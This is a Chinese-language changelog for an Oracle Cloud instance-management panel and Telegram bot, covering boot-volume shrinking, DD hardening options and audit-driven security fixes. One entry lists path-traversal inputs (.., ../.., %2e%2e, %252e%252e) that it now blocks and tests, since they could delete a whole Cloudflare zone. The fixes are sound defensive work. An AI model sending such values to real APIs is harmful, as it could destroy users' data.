- **缩容换盘回读校验**：第 ④ 步 `set_boot_volume` 成功返回后，立即独立回读实例的 boot volume attachment（`_verify_boot_volume_attached`），确认新盘 OCID 已 ATTACHED；仍是旧盘（或回读失败、无挂载）时该步直接报错失败，不许进入第 ⑤ 步，错误信息写清“换盘未生效：当前启动盘仍是 <旧盘 OCID>”。2026-12-06 第 5 次缩容面板日志称第 ④ 步成功，事后 OCI 实查旧盘仍挂着、新盘未挂接，面板却继续跑第 ⑤ 步白等 300 秒。
- **缩容 SSH 验证不再只探 22 端口**：`wait_for_ssh_port` 默认只探 22，而 DD 加固过的实例 SSH 在 16789 上，就算正常开机这步也会超时。现在不传端口时按 16789→22 顺序探测（与 `web/ssh.py` 的 `INSTANCE_SSH_PORTS` 一致），任一端口通即通过；调用方知道端口时可经 `shrink_boot_volume(ssh_port=…)` 指定（优先实例记录里存的端口）。实例记录里不存 SSH 端口（凭据库只有 ip/root 密码/时间/实例名），所以默认走顺序探测。
- **测试补齐**：`tests/test_boot_shrink.py` 新增 11 个（回读校验 4 个、全流程第 ④ 步拦截 1 个、ssh_port 透传 1 个、端口顺序探测 5 个）。

## [2.35.1] - 2026-12-06

本版是纯修补版（修订号 +1，无新功能）：缩容第 ① 步旧盘识别误匹配修掉（实跑发现）。

- **缩容旧盘识别误匹配**：`_matches_size` 按 GiB 与十进制 GB 两种口径各放 2% + 1GiB 下限匹配；47GiB 的盘约等于 50.5 十进制 GB，与 50 相差仅 0.93%，十进制口径也放过，于是 50GB→47GB 缩容时第 ① 步把 47GB 新盘也算成旧盘候选，报“找不到唯一的旧盘（50GB，未挂载）：候选 /dev/sdb, /dev/sdc”。现在十进制口径只放 0.1% 且不设下限（只认真正的十进制盘），GiB 口径保持 2% + 1GiB 下限（46.6G 显示 47GB 的情况仍能匹配）。报错时同时打印每个候选的实际字节数，便于排查。
- **回滚测试过时已修正**：`test_replace_failure_rolls_back` 仍按旧的“回滚盲换盘”行为断言（两次 replace、回滚也失败）；现在的回滚先查实时挂载关系，换盘干净失败时旧盘本来就挂着，跳过无意义的换回、如实报 rolled_back=True。测试已按现行设计改写。
- **测试补齐**：`tests/test_boot_shrink.py` 新增回归测试 2 个（47GiB 不匹配 50、50GB/47GB 实测布局唯一识别）。

## [2.35.0] - 2026-12-06

本版是功能版（次版本 +1）：DD 处加选项，可选是否安装 VPS 安全加固脚本。

- **DD 加“安装 VPS 安全加固脚本”开关**：此前 DD 选中后总是自动装加固脚本（`_dd_security_payload` 无条件传 `dd_security.sh`）。现在网页版创建页 DD 区域加一个复选框（默认勾选，保持现有行为；DD 关着时隐藏、不起作用），机器人端开机表单同步加一行（默认装）。关掉后 DD 完成只跑用户自己的初始化脚本，不传、不跑 `dd_security.sh`；SSH 公钥照常补回（DD 会清空 authorized_keys）。后端 `_dd_security_payload` 加 `install_security` 参数（默认 True），调用处与机器人端 `_start_dd_init` 同步传选项。
- **机器人端 DD 补同步**：此前机器人开 DD 只传用户脚本、从不装加固脚本（`handlers_extra._start_dd_init` 没走 `_dd_security_payload`），与网页版不同步。本次机器人端也走 `_dd_security_payload`（传加固文件、合并脚本、补 SSH 公钥），并把 `install_security` 存进抢机规格白名单（重启恢复后仍生效）。
- **测试补齐**：`tests/test_dd_init.py` 新增 3 个（开关开/关/关且无用户脚本）；`tests/test_web_api.py` 新增 1 个（API 关掉开关时不装加固）+ 默认值断言 1 个；`tests/test_boot_form.py` 新增 1 组（表单默认装、点选切换、预设透传、旧预设兜底、摘要行），键盘行数 17→18。

## [2.34.0] - 2026-12-06

本版是功能版（次版本 +1）：面板按内存自适应 worker 数，1 核 1GB 的机器不再被卡死。

- **面板按内存自适应 worker 数**：uvicorn `--workers 4` 时 4 个 worker 各吃 ~190MB，合计 ~800MB；在 1 核 1GB（E2.1.Micro）的机器上会把内存吃光、系统卡死。R-Bot 新版用 Rust 重构核心才轻量；M_Bot 是 Python，省内存最直接的办法就是 worker 数跟内存走。新增 `scripts/mbot-web-start.sh` 启动包装：内存 ≤1.5GB → 1 worker；≤3GB → 2 workers；>3GB → min(4, CPU 数)。install.sh 与 systemd 单元改走这个包装（端口作参数传）。单用户管理面板 1 个 worker 就够用。实测 .160（24GB）仍 4 workers 不变；1c1g 机器上 web 内存从 ~800MB 降到 ~190MB。（2026-12-06 实测：.160 上 web 4 workers 共 ~765MB + bot ~100MB，合计 ~900MB。）

## [2.33.3] - 2026-12-05

本版是纯修补版（修订号 +1，无新功能）：缩容拆盘用的 OCI 参数补进白名单（实跑发现）。

- **缩容拆盘参数补白名单**：实跑缩容 web-b2 在第 ③ 步“从 helper 拆下旧盘与新盘”失败，`_validate_cli_args` 拒了 `--volume-attachment-id`——S6 白名单里只有 `--boot-volume-attachment-id`，漏了数据盘 detach 用的 `--volume-attachment-id`。现在补进 `_CLI_VALUE_FLAGS`。此前的假 CLI 测试没走真校验，所以没抓到；本版补了回归测试：detach 拼出的参数原样过真白名单校验。（2026-12-05 实测：dd 拷盘已完成才在拆盘失败，40 分钟白费。）
- **测试补齐**：`tests/test_boot_shrink.py` 新增 1 个（detach 参数过真白名单校验）。

## [2.33.2] - 2026-12-05

本版是纯修补版（修订号 +1，无新功能）：缩容 SSH 主机密钥变更时报错明说（实机验证中发现）。

- **主机密钥变更报错明说**：辅助机重装/换过主机密钥后，面板 known_hosts 里还是旧密钥，paramiko 在认证前抛 `BadHostKeyException`，旧代码把它当普通连接失败、还被 22 端口不通的报错盖掉，误导去查端口。现在单独捕获：记待确认并报“主机密钥已变更（新指纹 …），请先在面板 Web SSH 里核对指纹并确认替换后再试”。（2026-12-05 实测：.35 的主机密钥已换，面板 known_hosts 里是旧密钥，正是这个报错。）
- **测试补齐**：`tests/test_web_boot_shrink.py` 新增 1 个（主机密钥变更时报明说、记待确认、只连一次）。

## [2.33.1] - 2026-12-05

本版是纯修补版（修订号 +1，无新功能）：缩容 SSH 支持密钥认证（实机验证中发现）。

- **缩容 SSH 支持密钥认证**：v2.33.0 的缩容只走密码 SSH，但加固过的辅助机（如 .35，`PasswordAuthentication no`）只允许密钥登录，缩容任务在第 ① 步“确认 helper 磁盘”就失败。现在 `_ssh_exec_password` 接受可选的守护密钥（`MBOT_GUARD_SSH_KEY`，默认 `/root/.ssh/rbot_guard`），先试密钥、再试密码；缩容路由没存密码但有守护密钥时也能启动。另修了一个报错掩盖问题：16789 上认证失败后，22 端口 TCP 不通的报错会盖掉真正的认证失败，现认证失败优先展示。
- **测试补齐**：`tests/test_web_boot_shrink.py` 新增 6 个（密钥先试、密钥被拒回落密码、认证失败不被 22 端口拒连掩盖、无密码无密钥直接报错、路由传守护密钥给 runner、无密码有密钥时可启动）。

## [2.33.0] - 2026-12-05

本版是功能版（次版本 +1）：新增启动盘缩容（把启动盘从大盘换成小盘）。

- **启动盘缩容**：OCI 启动盘只能扩不能缩，误扩（如 .66 从 47GB 误扩到 100GB）以前只能停机换盘手工处理。现在面板与机器人都有“缩容”入口：选目标大小（默认 47GB，即镜像默认）、辅助机、新盘、备份，两步确认后后台任务自动跑完——在辅助机上按磁盘大小定位两盘、把旧盘文件系统原样拷到新盘（整盘 dd，源盘数据在目标盘容量内；分区超长时改走分区级复制）、fsck 与挂载比对校验、拆下两盘、用 OCI 原生换盘接口把新盘设为实例启动盘（停机无盘的实例也能换）、开机后校验公网 IP 不变与 SSH 端口可达，验证通过后按选择删旧盘与备份。旧盘是安全网，验证不通过不删；换盘失败自动尝试换回旧盘。
- **关键修补（集成时发现）**：路由曾把辅助机的公网 IP 当成目标实例的期望 IP 传给后端，开机校验必定 mismatch、还会误触发回滚；已改成传目标实例的 IP（查不到时传空，后端自己再取），并补回归测试。
- **面板**：启动盘列表每行有“缩容”按钮，弹窗两步确认（第一步只拉取只读方案、不发任何修改请求；第二步才提交），方案里写明实例、旧→新容量、辅助机、备份名/大小、删旧盘与删备份的选择、新加坡缩容后总量；提交后轮询任务进度、显示实时日志。
- **机器人**：备份列表菜单新增“📉 引导卷缩容”，选停机实例、辅助机、新盘、备份，看方案、两步确认，后台跑完双通道通知结果；与面板调同一个后端函数。
- **测试补齐**：新增 `tests/test_boot_shrink.py`（54 个，后端：拷盘、换盘、回滚、删盘/删备份组合）、`tests/test_web_boot_shrink.py`（21 个，路由校验、方案预检、任务状态与锁）、`tests/test_tgbot_boot_shrink.py`（27 个，机器人选盘链、方案文案、确认、执行）与 `tests/test_panel_shrink_ui.py`（8 个，两步确认、方案展示、409 处理）。
- **占位 OCID 写法修正（审计发现）**：缩容弹窗里新启动盘 OCID 输入框的 placeholder 曾写成 `ocid1.bootvolume.oc1.…`（省略号），而“渲染后的 HTML 不含真实机密”测试只认 `ocid1.<类型>.oc1..xxxxxxxx` 形态的占位符——省略号不匹配，测试误报为真实 OCID；已改成标准占位形态 `ocid1.bootvolume.oc1..xxxxxxxx`。只是输入框提示文本，不影响功能。

## [2.32.4] - 2026-12-05

本版是纯修补版（修订号 +1，无新功能）：修复 Bark 推送全部失败。

- **Bark 推送 TypeError 修复**：v2.29.2 为 M-5 审计修复引入的 `_open_no_redirect` 把 `server_hostname` 传给了 `http.client.HTTPSConnection` 构造器，但标准库构造器不接受该参数——机器人每一次 Bark 发送都在构造连接时抛 `TypeError`，自 v2.29.2 起全部 Bark 通知（账单、抢机、开机成功等）都是坏的，调用方只拿到失败返回值、日志里无痕。本版改成构造时只传钉死的 IP，新增 `_PinnedHTTPSConnection` 重写 `connect()`：先按基类方式打到钉死的 IP，再用 `context.wrap_socket(sock, server_hostname=原域名)` 做 TLS，SNI 与证书校验仍用原域名（与 clouds/cloudflare 的 `check_ssl_expiry` 同款做法），钉死 IP 防 DNS 重绑定的安全边界不变。
- **测试补齐**：新增 `TestOpenNoRedirectHttps`（标准库构造器确实拒收 `server_hostname`；钉死连接 TCP 走 IP、TLS SNI 走域名；`_open_no_redirect` 的 https 全程端到端；https 分支同样不跟随重定向），并把 `TestM5PinnedBark` 两处旧测试的落点改到 `_PinnedHTTPSConnection`（旧落点 `http.client.HTTPSConnection` 已不再接收 `server_hostname`，且标准库 `HTTPSConnection.__init__` 里的显式 `super(HTTPSConnection, self)` 在该名被 patch 时会直接炸掉）。

## [2.32.3] - 2026-12-03

本版是纯修补版（修订号 +1，无新功能）：抢机镜像区域校验 + 抢机失败通知。

- **抢机镜像区域校验**：OCI 镜像是区域性的，网页抢机任务 web-g22/g23/g24（圣何塞 AMD_2026-12-03）用的镜像是新加坡的 OCID，launch 报 ResourceNotFound（“资源不存在”）、三次全失败。现在创建抢机任务时校验镜像 OCID 里的区域与任务区域一致，不一致直接拒绝（网页 400，文案点明镜像是哪个区、任务要哪个区），不再等 launch 失败才发现。守在共用入口 `start_grab_task`（网页创建与计划触发都拦）与网页创建接口（`/api/create`，提交前拦）及计划触发校验（`_validate_plan_runtime`）三处；占位符/解析不出的 OCID 不由本函数拦（另有占位符校验）。
- **抢机失败双通道通知**：以前只有抢机成功才发 Telegram + Bark，失败全静默（web-g22/23/24 失败用户只能自己去面板看）。现在任务标 failed 时同样双通道推送一次（含任务名、形状、账号/区域与失败原因），与成功通知对称；每个失败任务只发一次（不在每次抢机尝试时发），配额不足失败也通知；notify 为空（抢机计划等内部触发）时不通知；通知本身失败只记日志、不影响任务。
- **测试补齐**：新增 `test_grab_image_region.py`（镜像区域解析、新加坡镜像+圣何塞任务拒绝且文案点明两区、匹配放行、占位符不拦、`start_grab_task` 跨区镜像不建任务）与 `TestNotifyGrabFailure`（失败通知一次且含任务名与原因、无 notify 不发、配额不足通知、通知失败不拖垮任务）。

## [2.32.2] - 2026-12-03

本版是纯修补版（修订号 +1，无新功能）：CPU 型号显示加数据清洗、A1 形状精确匹配（ChatGPT 审 v2.32.1 后的必须补项）。

- **CPU 型号显示加 normalize 清洗**：`cpuModelLabel()` 先过 `normalizeCpuModel()`，非字符串、空串、纯空白、以及 "Unknown"、"N/A"、"None"、"null"、"undefined"、"not detected"、"未检测"（大小写不敏感）一律按未检测处理，不再直接显示脏数据；实测型号（7742、7J13 等）原样显示。不用严格白名单（Oracle 以后可能加新型号）。
- **A1 形状精确匹配**：`isA1Shape()` 只认 `VM.STANDARD.A1`（后跟 "." 或结尾）与裸 "A1"，形状里只是含有 "A1" 子串（如 XA1）不再误判成 A1。A1 的显示文案不变，仍是“A1配额内免费”（有意的产品决定）。
- **CPU 缓存已核实无须改**：缓存按实例 OCID 索引；SSH 检测失败不覆盖已有有效缓存（只在检测成功时写）；缓存文件损坏时安全回落为空（按未检测处理）。三项都已成立，本版不动缓存代码。
- **测试补齐**：新增 `test_normalize_cpu_model_and_a1_shape`，覆盖 E2+null/空串/空白/Unknown/N/A → 未检测、实测 7742/7J13 原样显示、真 A1 仍显示免费额度标签、XA1 不算 A1；卡片、详情、刷新三处共用 `cpuModelLabel()`，无第二条写死 7J13 的显示路径（已全局 grep 核实）。

## [2.32.1] - 2026-12-03

本版是纯修补版（修订号 +1，无新功能）：实例卡片 CPU 型号不再猜测。

- **实例卡片 CPU 型号不再回落成 7J13**：以前没测到型号的 E2 实例，卡片直接显示“AMD EPYC 7J13”——这是写死的假设，不是实测。抢机时查不到型号会暂留实例（不释放），所以没验明的 E2 可能是 7742/7551；线上就有一台 AMD_2026-12-01 被卡片标成 7J13，实际 SSH 上去 lscpu 是 7742。现在没测到的 E2 显示“未检测”，只显示实测型号；机器人端本来就只显示实测值，不用改。相关测试同步改：没型号的 E2 断言显示“未检测”、不出现 7J13。

## [2.32.0] - 2026-11-30

本版是功能移除版（次版本 +1）：彻底移除演示模式（demo.youu.eu.org 演示站已于 2026-11-30 下线，演示模式代码随之删除），并包含实例卡片改名。

- **实例卡片改名**：卡片与详情里的“初始开机密码”改名为“SSH连接密码”（英文 "SSH password"），网页版与机器人端同步；不加复制按钮，密码仍只在创建时显示一次、创建后不再进浏览器（S2 规则不变）。

- **演示模式彻底移除**：删除 `web/demo_data.py`（模拟数据模块，918 行）及全部 `DEMO_MODE` / `demo_data` / `is_demo` 开关与分支——Web 端（`web/config.py`、`web/deps.py`、`web/ssh.py`、`web/app.py`、instances/volumes/create/quota/cloudreport/auth/profiles/boot_backups/pages/bind_domain/system 路由）与机器人端（`tgbot/config.py`、`tgbot/handlers.py`、`tgbot/handlers_extra.py` 的演示写操作拦截与确认门）同步删除；登录页演示提示、顶栏演示徽标与相关 i18n 文案一并移除；`/api/auth/me` 响应不再含 `demoMode` 字段。演示账号、演示登录与演示写拦截全部失效，面板与机器人只剩真实模式。演示模式相关测试（`tests/test_demo_mode.py` 及各审计组测试中的演示用例）同步删除，全量测试保持通过。

## [2.31.2] - 2026-11-30

本版是纯修补版（修订号 +1，无新功能）：ChatGPT 与 Gemini 两轮外部审计（审 v2.30.0）的已核实发现修补。另含 v2.31.1 的主机密钥确认前端修复（该版未推，本次一并推送）。

- **C-14（高）DNS 删除接口 record_id=".." 可穿越成删除整个 Cloudflare Zone**：路由层与 CloudflareClient 的 _request 层双重校验，ID 只认 32 位小写十六进制，全部路径拼接收敛到 _safe_path；回归覆盖 ..、../..、%2e%2e、%252e%252e、斜杠、反斜杠。
- **C-20（高，条件性）Telegram 一键登录链接 Host 劫持**：删掉 request.base_url 回落，PANEL_URL 为空或非 https 时拒绝发码（503），启动时空 PANEL_URL 打醒目告警；链接改 URL fragment（/login#token=...），token 不再进查询串与 nginx access_log；install.sh 加 default_server，未知 Host 直接 return 444。生产已确认安全（.160 的 MBOT_PANEL_URL 仍在），本次是代码侧加固。
- **C-07（中）SFTP 上传目标符号链接绕过**：直接上传与分块完成在 open 前 lstat 目标文件，符号链接拒绝写入。
- **C-08（低）超限上传删旧文件**：打开前预判总大小，超限直接 413、不 open，旧文件不被截断。
- **C-13（中）XFF 首条目信任致 IP 伪造**：应用层取 XFF 最后一条；install.sh 三个面板 vhost 的 XFF/X-Real-IP 改只发 $remote_addr，并加 real_ip（Cloudflare 官方网段 + CF-Connecting-IP），删掉原样抄 CF-Connecting-IP 的 map。
- **C-11（中）install.sh cf_api() 凭据进 curl 命令行**：改 0600 临时 --config 文件传 header，用完即删。
- **C-16（中）+ G-02（低）add_ssh_keys**：严格公钥格式校验 + shlex.quote 代 repr() + grep -Fq 修 marker 误判；_validate_plan_ssh_keys_file 改逐行校验。
- **C-21（中）Telegram 发码限流竞态**：原子化 reserve_send()（查+预留同一 BEGIN IMMEDIATE 事务），发送失败释放预留。
- **C-22（中）rkhunter 有警告仍更新基线**：有警告/失败时跳过 --propupd，需 MBOT_RKHUNTER_FORCE_PROPUPD=1 显式确认。
- **C-02（中，部分属实）低权 Policy 黑名单**：补 manage identity-providers / api-keys / auth-tokens / customer-secret-keys，检查前空白归一化；旧语句合并改白名单制（只保留预期语句与 read/inspect 类动词，另保留 manage usage-budgets 账单合法扩展）；manage users 只在账单策略上下文禁，用户管理策略的预期授予保留（是否继续创建带 manage-users 的低权用户仍待用户定夺）。
- **C-15（高条件性，部分属实）DD 首次连接 TOFU**：pin 下的指纹写进 DD 完成通知供事后比对，不暂停自动化。
- **C-18（低）dd_init 被吞的传输异常记 warning 日志**。
- **C-23（低）TelegramCodeStore / MagicLoginStore 加 MAX_STORED 上限与过期清理**（仿照 captcha）。
- **C-24（低）vps_security_guard 基线扩展到 unit 文件 + drop-in 哈希与 ExecStart/ExecStartPre**；顺带修好 check_persistence 的前置 bug（diff 取 unit 名用了 $1 恒为 ">"，新增服务从未被真正检查）。
- **C-01 / C-19 / C-25（低）三处原始异常回显改固定文案 + 服务端日志**（另含 tgbot/cf_config.py 的 SSH 失败原文与机器人端同一外泄口）。
- **C-05 / C-06 / C-04（低）MCP 加固**：method 类型校验、_redact 补 IPv6 正则、非字典返回拒绝。
- **C-09（低）known_hosts 读—改—写加 flock；C-10（低）WS 票据惰性清理过期条目**。
- **C-12 / G-01 pin 仍为 v2.29.1（未动）**：GitHub 上 v2.30.0/v2.31.0/v2.31.1 的 tag 均不存在（git ls-remote 只见 v2.29.0/v2.29.1），建 tag 需用户另行批准，本次不移动 pin。
- 误报 C-03、C-17 与有意设计 C-27、观察项 C-26 不修。

## [2.31.1] - 2026-11-30

本版是纯修补版（修订号 +1，无新功能）：补上前端缺失的主机密钥指纹确认流程，串行控制台首次连接不再死在“未知主机密钥”上。

- **串行控制台首次连接报“未知主机密钥”（用户 2026-11-30 报告，1admin-ARM）**：点“直接连接”时后端按设计返回 409 unknown_host_key（带主机、端口、指纹），但前端从来没有实现确认流程——`POST /api/ssh/known-hosts/confirm` 这个接口一直存在，文档也写着“前端展示指纹让用户核对”，实际三路直连（串行控制台、终端手动连接、实例卡片一键直连）都只 toast 报错，没有任何确认入口，首次连新主机永远走不通。修法：`web/static/js/app.js` 新增共享的 `MBot.confirmHostKey`（弹指纹确认框：主机、端口、密钥类型、指纹；密钥变了时额外显示原指纹并标红警告，确认后调 confirm 接口入库，调用方再重连）；串行控制台直连最多试 3 次（网关与实例两把密钥各确认一次也能一次点通），终端手动连接与一键直连确认后各重连一次。机器人端不用改（它本来就指引用户去面板确认，现在面板真能确认了）。回归：`tests/test_web_ssh.py` 新增 409 形态测试（一键直连、串行控制台未知/变更两种）与确认后重连全流程测试（指纹不对 404、指纹对了入库、重连成功）；`tests/test_panel_ui_fixes.py` 新增 `TestConsoleHostKeyConfirm`（真实 JS + DOM 桩：409 后弹框含指纹、点确认发 confirm 再重连并跳终端页、点取消只报一次错不重连）；`tests/dom_harness.js` 的 fetch 桩新增 `__sequence`（每次调用返回不同响应，供“第一次 409、第二次成功”这类场景）。

## [2.31.0] - 2026-11-30

本版是功能版（次版本 +1）：新账号自动识别部署值，创建表单不再需要手工改 region_plans.json。

- **新账号自动识别（用户 2026-11-30 要求“如果新添加账号也要自动识别”）**：创建表单（网页与机器人共用 `tgbot/boot_form.py` 的 `get_deploy_defaults`）取不到静态配置时，现向 OCI 发现一次——可用域（identity 列表）、子网（`sdk_list_subnets`，只认 AVAILABLE；名字带 public 的优先，没有 public 标记时有且仅有一个可用子网才用，多个分不出时宁可空着让手选）、镜像（Canonical Ubuntu 24.04 与 Oracle Linux 各架构最新版，按创建时间倒序取每架构第一条）。发现的值自动填上，并回写进 `region_plans.json`（只补缺失的键，手工值绝不覆盖；原子写盘 0600），下次直接走静态配置。发现结果缓存 1 小时、空结果只缓存 5 分钟；任一步失败只记日志、静默回退环境变量默认值，表单永不因此阻塞。新增 `oci/client.py` 的 `sdk_list_availability_domains` / `sdk_list_images` 与 `tgbot/config.py` 的 `discover_region_plan` / `save_region_plan` / `get_discovered_region_plan`。回归：`tests/test_region_plan_discovery.py` 新增 14 项（单子网、public 优先、多子网不猜、无子网只填可用域、已终止子网忽略、OCI 失败回退、回写不覆盖手工值、保留其他账号、缓存与短 TTL、静态配置优先且跳过发现、发现失败回退环境变量）；`tests/test_boot_form.py` 的无 plan 回退测试改为同时关掉发现，保持纯回退语义。

## [2.30.0] - 2026-11-30

本版是功能版（次版本 +1）：实例卡片密码格加编辑/删除按钮；修复抢机报“不允许的 OCI CLI 参数”。

- **卡片密码格加编辑/删除按钮（用户 2026-11-30 要求）**：已存密码的卡片在掩码 •••••••• 后面显示“编辑密码”“删除密码”两个按钮（密码格是 flex-wrap，宽卡跟在掩码后面一行、窄卡自动换行，不用缩写）。点删除先弹确认框，说明只删除面板和机器人里存的那份密码、VPS 上的 root 密码不会变、机器本身也不动；点确认后调新增的 `DELETE /api/instances/{id}/password` 接口删凭据库条目，卡片回到补填输入框；点取消则什么都不做。默认仍保存密码：新机开机照旧自动存，只删手动点的这一条。回归：`tests/test_web_instance_password.py` 新增 `TestDeleteInstancePasswordApi`（删后 GET 变 false、幂等、未登录 401、演示模式拒绝）；`tests/test_panel_ui_fixes.py` 新增三项卡片删除 DOM 测试（确认框文案含 VPS 不变、确认后发 DELETE 且卡片回补填态、取消不发请求）。
- **抢机报“不允许的 OCI CLI 参数：'--assign-public-ip'”（用户 2026-11-30 报告，E2.1.Micro 新加坡 amd_2026-11-30 任务）**：S6 审计加的 OCI CLI 参数白名单漏了抢机/建机/启动盘恢复都在用的 `--assign-public-ip`（值型，true/false），还漏了 `--assign-ipv6-ip`，抢机每次都在校验这一步抛 ValueError、命令根本没发到 OCI。修法：白名单补上这两个参数；全仓库扫了一遍，其余在用的 CLI 参数都在白名单里（git/pip 的 `--tags` 等不是 OCI 参数，不用加）。回归：`TestCliArgValidation` 新增完整 launch 参数过校验；`TestLaunchOptions` 新增 Grabber 拼出的参数原样过校验（这次漏网就是因为以前只测通用参数、没测真实 launch 参数）。

## [2.29.3] - 2026-11-30

本版是纯修补版（修订号 +1，无新功能）：修复实例管理页切换账号/区域失效的问题。

- **实例页切换账号/区域失效（用户 2026-11-30 报告）**：在实例管理页把 Profile 从圣何塞切到新加坡（或切二级区域）时，列表一直停在旧账号上，刷新按钮也不起作用。根因：`web/static/js/instances.js` 的 `render()` 在加载中分支里用了未定义的 `esc`（`esc` 只在卡片 map 回调里局部定义过），切换 handler 先调 `render()` 显示“加载中…”就抛 `ReferenceError: esc is not defined`，后面的 `loadInstances()` 根本没跑、请求没发出；`loadInstances()` 的 catch 里也是裸 `esc`，加载失败时连报错都显示不出来。服务端核实无问题：`/api/instances` 对圣何塞/新加坡/首尔/芝加哥四个组合都返回了正确列表。修法：`render()` 开头定义 `var esc = MBot.escapeHtml;`，catch 里改用 `MBot.escapeHtml`（与其他页面 render() 开头的定义方式一致）。回归：`tests/test_panel_ui_fixes.py` 新增 `TestProfileRegionSwitch`（DOM 桩跑真实 app.js + instances.js：圣何塞进页 → 切新加坡 → 切首尔，断言请求与列表都跟着换、无 JS 报错）；已验证该测试在旧代码上失败、在新代码上通过。注意：刷新按钮走同一条 `render()` 加载分支，之前同样失效，本次一并修好。

## [2.29.2] - 2026-11-30

本版是纯修补版（修订号 +1，无新功能）：第八份审计（基于 GitHub v2.29.1，head 65a64c3c）与 ChatGPT 外部审计全 6 批（审 GitHub v2.29.0，用户贴回，Parent 逐项对本地 v2.29.1 代码核对后转交）的发现修补，另含钉死锚点挪到 v2.29.1 与哨兵黑盒侦察 bot.136137.xyz 的响应头问题。本轮按用户 06:48 指示“继续修，继续共同审计，共出方案修”：每项发现的报告里都写了修法方案（根因、选的修法、为什么不选别的、残余风险），供与 ChatGPT/Gemini 的修法方向逐项对照；本版随后会重新打包分批发给 ChatGPT 与 Gemini 做回归审计，新发现进下一轮。

### 第八份审计发现与修补（基于 GitHub v2.29.1，head 65a64c3c）
审计分三组进行（Web 面板、Telegram 机器人 + 配置/密钥存储、仓库泄露 + 安装/脚本/OCI 供应链），另复核上一轮残留 L7/M12/M13 与 v2.29.1 各修补的回归。核实通过、无需改动的有：L7（SameSite=lax 兜底成立，维持现状）、M12（lego 锚点是经官方 tarball 哈希校验后解出的二进制哈希，链条完整；钉死的两个 tarball SHA256 未能与上游独立比对，记为未核实）、M13 已做缓解（Bark 与代理保存时 fail-closed、发送前复核、禁跟随重定向，残留 TOCTOU 见供应链 M-5）、v2.28.0 抽查均仍在；GPG 仍为 warn-only（按要求不当成发现）；流量看门狗缺 iptables 时明确告警并记日志（不是静默失败）。

**Web 面板 + IAM 核心：**
- **H1（高）**：跨进程删锁只锁住了 Web，Bot 进程完全在锁外。v2.29.1 的 F5 锁只在 Web 路由内生效，Bot 三路删除直接调核心函数从不持锁，两个最后管理员可被并发删光（删用户无 OCI 服务端兜底）。修法：锁抽成 Web 与 Bot 共用的 `oci/delete_lock.py`（`CrossProcessDeleteLock`，进程内 threading.Lock + fcntl.flock，锁文件 `<DATA_DIR>/iam_delete.lock`，0600、永久保留，拿不到锁 fail-closed），Web 四路改用该模块；没选“核心层 `delete_user` 内持锁”（Web 四路会重复持锁，须做可重入处理，且 Bot 接线后易双重加锁死锁）。
- **H2（高）+ L2（低）**：角色表 `set_role`/`remove_role` 无文件锁，并发写会丢更新（审计员模拟第 0 次迭代即复现，极端情况下降级可被悄悄撤销）；`oci/protected_admins.py` 的增删是同款无锁读-改-写。修法：两处各加与 `tgbot/instance_credentials.py` 同款的 `_locked()`（threading.Lock + flock，锁文件在数据文件同目录、0600、永不删除），“查损坏 → 读表 → 写盘”全程持锁、单次读表定状态，L2 的两次读 TOCTOU 一并消除；没选“改数据库/加版本号乐观锁”（小 JSON 文件，文件锁改动最小且与原子写盘正交）。
- **M1（中）**：`_resolve_group_name` 无 tenancy 时直接信任传入的 `group_name`。修法：无 `tenancy_id` 时返回 `None` 不再返回 claimed；`add_user_to_group` 在 `resolved_name is None` 时一律拒绝，删掉“名单为空（bootstrap）时放行”分支；三个内部调用方补传已有的 `tenancy_id`。没选“仅在 Administrators 目标时拒绝”（仍留非管理员组的谎报空间，且与移组的严格分支不一致）。
- **L1（低）**：`grabber_plans.json` 的 HMAC 可被“裸 list”格式降级绕过（裸 list 只告警一次就自动重签）。修法：裸 list 只在 mtime 早于签名功能上线时间（2026-11-30 00:00 CST）时才自动重签，更新的裸 list 一律按 `tampered` 拒绝；没选“直接删 legacy 分支”（现存合法旧计划文件仍需一次迁移）。
- **L3（低）**：删锁、角色表、受保护名单与凭据锁的 chmod 0600 失败只记 warning。修法：四处统一抛 `OSError`，与 `web/security.py:atomic_write_json` 看齐。
- **L4（低）**：环境变量代理 `MBOT_OCI_PROXY` 绕过 SSRF 校验。修法：`oci/client.py` 新增 `validate_effective_oci_proxy()`，`web/app.py::_lifespan` 启动时对生效代理（无论环境变量还是配置文件）校验一次，非法时记 error、拒绝使用代理，不阻塞启动；没选“非法时拒绝启动”（代理非法不应让整个面板起不来）。Bot 进程启动校验由 Bot 组补（见下）。
- **L5（低）**：WebSSH `require_auth` 的 demo 检查 fail-open 于异常（`except Exception: pass`）。修法：demo 模块 import 失败 → 拒绝（REST 503 / WS 关闭 4403）；demo 比较移到 try 外，比较异常按 500 传播，永不放行。
- **L6（低）**：演示模式下 `POST /api/auth/reauth` 未被拦截。修法：加进 `DEMO_BLOCKED_PREFIXES`，与 change-password 同款。
- **L7（低）**：监控的城市查询 `urlopen` 默认跟随重定向。修法：改走拒绝重定向的 opener（3xx 一律当错误）；Bark 的 DNS 重绑定钉死已由供应链组以 M-5 落地。

**Telegram 机器人 + 配置/密钥存储：**
- **H-1（高）**：Web 删账号后，Bot 进程内已删账号仍可继续使用（H2 修补不完整：`reload_profiles()` 无调用方，内存快照与 signer 缓存无失效路径）。修法：`tgbot/services.py` 新增 `validate_current_profile()`，每次取客户端前按磁盘重算校验当前 profile，已删即刷新全局表、清 `_OCI_CLIENTS` 缓存、清 `user_data` 里的已选账号/区域并拒绝；账号切换菜单打开前先 `reload_profiles()`。没选“信号/控制文件/重启 Bot 通知”（多一个跨进程通知通道就多一个失效模式与误触面，且 Bot 重启会打断抢机等长任务）。残余：磁盘重算本身失败时记 warning 不拦；只读展示仍可能短暂显示已删账号。
- **H1（高）**：删锁 Bot 侧接线。修法：删用户/删组/删 Policy/移出组全部收进共享锁，新增 `_locked_delete_user` 等四个包装（锁内最后一次预查 + 删除），经 `run_sync(...)` 在线程池里执行。关键约束：锁不可重入，在事件循环线程里拿锁再 `await run_sync` 会阻塞整个事件循环、另一回调等锁即死锁，所以唯一稳妥做法是把“持锁 + 重查 + 删除”整个放进线程池任务；并发测试实测验证（两个线程并发删同一最后管理员只有 1 次 `delete_user` 调用）。核心层 `oci/iam.py` 未改、未再持锁。
- **M-1（中）**：Nonce 只绑定“回调↔记录”，执行时未把解析出的目标与记录的 `target_id` 再对一次（列表漂移后 idx 可指向另一目标，删错组/Policy/用户/API Key）。修法：门 4 消费时返回完整 `target_id`，执行分支解析目标后完整值比对，不一致直接拒绝；没选“把记录保留到执行完再消费”（重放窗口拖到执行分支之后，且需改 nonce 生命周期）。
